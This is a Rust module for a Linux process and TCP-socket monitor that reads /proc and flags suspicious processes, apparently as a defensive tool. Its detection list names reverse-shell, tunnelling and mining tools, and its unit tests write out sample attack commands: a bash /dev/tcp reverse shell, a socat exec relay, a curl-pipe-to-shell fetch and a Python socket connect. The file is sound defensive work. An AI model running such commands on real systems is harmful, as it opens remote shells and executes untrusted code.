//! /proc readers: process table and TCP sockets, plus the classifiers.

use std::collections::HashSet;
use std::fs;
use std::net::{Ipv4Addr, Ipv6Addr};

#[derive(Debug, Clone)]
pub struct Proc {
    pub pid: i32,
    pub comm: String,
    pub cmdline: String,
    pub starttime: u64,
    pub exe_deleted: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Conn {
    pub local: String,
    pub remote: String,
    pub remote_port: u16,
    pub inode: u64,
}

pub fn list_processes() -> Vec<Proc> {
    let Ok(dir) = fs::read_dir("/proc") else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for entry in dir.flatten() {
        let name = entry.file_name();
        let Some(pid) = name.to_str().and_then(|s| s.parse::<i32>().ok()) else {
            continue;
        };
        let Some((comm, starttime)) = read_stat(pid) else {
            continue;
        };
        out.push(Proc {
            pid,
            comm,
            cmdline: read_cmdline(pid),
            starttime,
            exe_deleted: read_exe_deleted(pid),
        });
    }
    out
}

fn read_stat(pid: i32) -> Option<(String, u64)> {
    let stat = fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
    parse_stat(&stat)
}

/// Field 22 is starttime; `comm` may contain spaces and parens, so the split
/// happens after the last ')'.
pub fn parse_stat(stat: &str) -> Option<(String, u64)> {
    let open = stat.find('(')?;
    let close = stat.rfind(')')?;
    if close < open {
        return None;
    }
    let comm = stat[open + 1..close].to_string();
    let rest: Vec<&str> = stat[close + 1..].split_whitespace().collect();
    let starttime = rest.get(19)?.parse::<u64>().ok()?;
    Some((comm, starttime))
}

fn read_cmdline(pid: i32) -> String {
    let raw = fs::read(format!("/proc/{pid}/cmdline")).unwrap_or_default();
    let joined: Vec<String> = raw
        .split(|b| *b == 0)
        .filter(|s| !s.is_empty())
        .map(|s| String::from_utf8_lossy(s).into_owned())
        .collect();
    joined.join(" ")
}

fn read_exe_deleted(pid: i32) -> bool {
    fs::read_link(format!("/proc/{pid}/exe"))
        .map(|p| p.to_string_lossy().ends_with(" (deleted)"))
        .unwrap_or(false)
}

pub fn established(allow_ports: &[u16]) -> Vec<Conn> {
    let mut out = Vec::new();
    for (path, v6) in [("/proc/net/tcp", false), ("/proc/net/tcp6", true)] {
        if let Ok(raw) = fs::read_to_string(path) {
            out.extend(parse_net(&raw, v6, allow_ports));
        }
    }
    out
}

pub fn parse_net(raw: &str, v6: bool, allow_ports: &[u16]) -> Vec<Conn> {
    let mut out = Vec::new();
    for line in raw.lines().skip(1) {
        let f: Vec<&str> = line.split_whitespace().collect();
        if f.len() < 10 || f[3] != "01" {
            continue;
        }
        let Some((remote_ip, remote_port)) = decode_addr(f[2], v6) else {
            continue;
        };
        if remote_port == 0 || allow_ports.contains(&remote_port) {
            continue;
        }
        // Loopback peers are local tooling, not an incoming player.
        if remote_ip.is_loopback() || remote_ip.is_unspecified() {
            continue;
        }
        let Ok(inode) = f[9].parse::<u64>() else {
            continue;
        };
        let local = f[1].to_string();
        out.push(Conn {
            local,
            remote: remote_ip.as_text(),
            remote_port,
            inode,
        });
    }
    out
}

enum Ip {
    V4(Ipv4Addr),
    V6(Ipv6Addr),
}

impl Ip {
    fn is_loopback(&self) -> bool {
        match self {
            Ip::V4(a) => a.is_loopback(),
            Ip::V6(a) => {
                a.is_loopback()
                    || a.to_ipv4_mapped()
                        .map(|v4| v4.is_loopback())
                        .unwrap_or(false)
            }
        }
    }

    fn is_unspecified(&self) -> bool {
        match self {
            Ip::V4(a) => a.is_unspecified(),
            Ip::V6(a) => {
                a.is_unspecified()
                    || a.to_ipv4_mapped()
                        .map(|v4| v4.is_unspecified())
                        .unwrap_or(false)
            }
        }
    }

    fn as_text(&self) -> String {
        match self {
            Ip::V4(a) => a.to_string(),
            Ip::V6(a) => a.to_string(),
        }
    }
}

fn decode_addr(field: &str, v6: bool) -> Option<(Ip, u16)> {
    let (addr, port) = field.split_once(':')?;
    let port = u16::from_str_radix(port, 16).ok()?;
    if v6 {
        if addr.len() != 32 {
            return None;
        }
        let mut bytes = [0u8; 16];
        for (i, chunk) in addr.as_bytes().chunks(8).enumerate() {
            let word = u32::from_str_radix(std::str::from_utf8(chunk).ok()?, 16).ok()?;
            bytes[i * 4..i * 4 + 4].copy_from_slice(&word.to_le_bytes());
        }
        Some((Ip::V6(Ipv6Addr::from(bytes)), port))
    } else {
        if addr.len() != 8 {
            return None;
        }
        let word = u32::from_str_radix(addr, 16).ok()?;
        Some((Ip::V4(Ipv4Addr::from(word.to_le_bytes())), port))
    }
}

/// Maps a socket inode to the pid holding it.
pub fn pid_for_inode(inode: u64) -> Option<i32> {
    let dir = fs::read_dir("/proc").ok()?;
    let needle = format!("socket:[{inode}]");
    for entry in dir.flatten() {
        let Some(pid) = entry
            .file_name()
            .to_str()
            .and_then(|s| s.parse::<i32>().ok())
        else {
            continue;
        };
        let Ok(fds) = fs::read_dir(format!("/proc/{pid}/fd")) else {
            continue;
        };
        for fd in fds.flatten() {
            if fs::read_link(fd.path())
                .map(|p| p.to_string_lossy() == needle)
                .unwrap_or(false)
            {
                return Some(pid);
            }
        }
    }
    None
}

pub struct Verdict {
    pub reason: String,
    pub killable: bool,
}

const PATTERNS: &[(&str, &str)] = &[
    ("/dev/tcp/", "reverse shell bash /dev/tcp"),
    ("/dev/udp/", "shell bash /dev/udp"),
    ("nc -e", "shell netcat -e"),
    ("ncat -e", "shell ncat -e"),
    ("nc.traditional", "shell netcat"),
    ("bash -i", "bash interactif"),
    ("sh -i", "sh interactif"),
    ("mkfifo", "shell par tube nommé"),
    ("fsockopen", "reverse shell php"),
    ("base64 -d", "charge obfusquée"),
    ("meterpreter", "meterpreter"),
    ("chisel", "outil de tunnel"),
    ("ligolo", "outil de tunnel"),
    ("ssh -R", "tunnel ssh inverse"),
    ("xmrig", "mineur de crypto"),
    ("kdevtmpfsi", "mineur connu"),
    ("kinsing", "mineur connu"),
];

pub fn classify(p: &Proc, self_pid: i32) -> Option<Verdict> {
    if p.pid == self_pid {
        return None;
    }
    let line = format!("{} {}", p.comm, p.cmdline).to_lowercase();
    if line.trim().is_empty() {
        return None;
    }
    if p.exe_deleted {
        return Some(Verdict {
            reason: "binaire délié après démarrage (fileless)".to_string(),
            killable: true,
        });
    }
    for (needle, label) in PATTERNS {
        if line.contains(needle) {
            return Some(Verdict {
                reason: format!("{label}: {}", truncate(&p.cmdline, 120)),
                killable: true,
            });
        }
    }
    if line.contains("socat") && (line.contains("exec") || line.contains("system")) {
        return Some(Verdict {
            reason: format!("relais socat : {}", truncate(&p.cmdline, 120)),
            killable: true,
        });
    }
    if (line.contains("python") || line.contains("perl") || line.contains("ruby"))
        && line.contains("socket")
        && (line.contains("connect") || line.contains("dup2"))
    {
        return Some(Verdict {
            reason: format!("reverse shell en script : {}", truncate(&p.cmdline, 120)),
            killable: true,
        });
    }
    if (line.contains("curl") || line.contains("wget"))
        && (line.contains("| sh") || line.contains("|sh") || line.contains("| bash"))
    {
        return Some(Verdict {
            reason: format!(
                "charge distante envoyée au shell : {}",
                truncate(&p.cmdline, 120)
            ),
            killable: true,
        });
    }
    if line.starts_with("/dev/shm/") || line.contains(" /dev/shm/") {
        return Some(Verdict {
            reason: format!("exécution depuis /dev/shm : {}", truncate(&p.cmdline, 120)),
            killable: false,
        });
    }
    None
}

fn truncate(s: &str, max: usize) -> String {
    if s.len() <= max {
        return s.to_string();
    }
    let mut end = max;
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    format!("{}…", &s[..end])
}

pub fn inodes(conns: &[Conn]) -> HashSet<u64> {
    conns.iter().map(|c| c.inode).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn stat_with_spaces_in_comm() {
        let line =
            "1234 (my prog) S 1 1234 1234 0 -1 4194560 100 0 0 0 1 2 0 0 20 0 1 0 987654 1000 100";
        let (comm, start) = parse_stat(line).unwrap();
        assert_eq!(comm, "my prog");
        assert_eq!(start, 987654);
    }

    #[test]
    fn stat_rejects_garbage() {
        assert!(parse_stat("").is_none());
        assert!(parse_stat("12 no-parens here").is_none());
        assert!(parse_stat("12 (x) S 1").is_none());
    }

    #[test]
    fn tcp4_established_only() {
        let raw = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100007F:1F90 0A00000A:C350 01 00000000:00000000 00:00000000 00000000     0        0 4242 1
   1: 0100007F:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 4243 1
   2: 0100007F:1F90 0100007F:9C40 01 00000000:00000000 00:00000000 00000000     0        0 4244 1
";
        let conns = parse_net(raw, false, &[]);
        assert_eq!(conns.len(), 1);
        assert_eq!(conns[0].remote, "10.0.0.10");
        assert_eq!(conns[0].remote_port, 50000);
        assert_eq!(conns[0].inode, 4242);
    }

    #[test]
    fn allowed_ports_are_skipped() {
        let raw = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100007F:1F90 0A00000A:01BB 01 00000000:00000000 00:00000000 00000000     0        0 4242 1
";
        assert!(parse_net(raw, false, &[443]).is_empty());
        assert_eq!(parse_net(raw, false, &[]).len(), 1);
    }

    #[test]
    fn tcp6_decoding() {
        let raw = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000000000000000000000000000:1F90 B80D0120000000000000000001000000:1F90 01 00000000:00000000 00:00000000 00000000     0        0 77 1
";
        let conns = parse_net(raw, true, &[]);
        assert_eq!(conns.len(), 1);
        assert_eq!(conns[0].remote, "2001:db8::1");
    }

    #[test]
    fn loopback_peers_are_ignored() {
        let raw = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100007F:1F90 0100007F:C350 01 00000000:00000000 00:00000000 00000000     0        0 4242 1
   1: 00000000000000000000000000000000:1F90 00000000000000000000000001000000:1F90 01 00000000:00000000 00:00000000 00000000     0        0 4243 1
";
        assert!(parse_net(raw, false, &[]).is_empty());
        assert!(parse_net(raw, true, &[]).is_empty());
    }

    #[test]
    fn classify_common_payloads() {
        let mk = |cmd: &str| Proc {
            pid: 42,
            comm: "bash".into(),
            cmdline: cmd.into(),
            starttime: 1,
            exe_deleted: false,
        };
        assert!(classify(&mk("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"), 1).is_some());
        assert!(classify(&mk("socat TCP:10.0.0.1:4444 EXEC:/bin/sh"), 1).is_some());
        assert!(classify(&mk("curl http://x/y.sh | sh"), 1).is_some());
        assert!(classify(&mk("python3 -c import socket;s.connect(('1.2.3.4',9))"), 1).is_some());
        assert!(classify(&mk("/usr/sbin/sshd -D"), 1).is_none());
        assert!(classify(&mk("vim /etc/passwd"), 1).is_none());
        assert!(classify(&mk("bash -i"), 42).is_none(), "self is ignored");
    }

    #[test]
    fn deleted_binary_is_flagged() {
        let p = Proc {
            pid: 7,
            comm: "x".into(),
            cmdline: String::new(),
            starttime: 1,
            exe_deleted: true,
        };
        assert!(classify(&p, 1).is_some());
    }
}
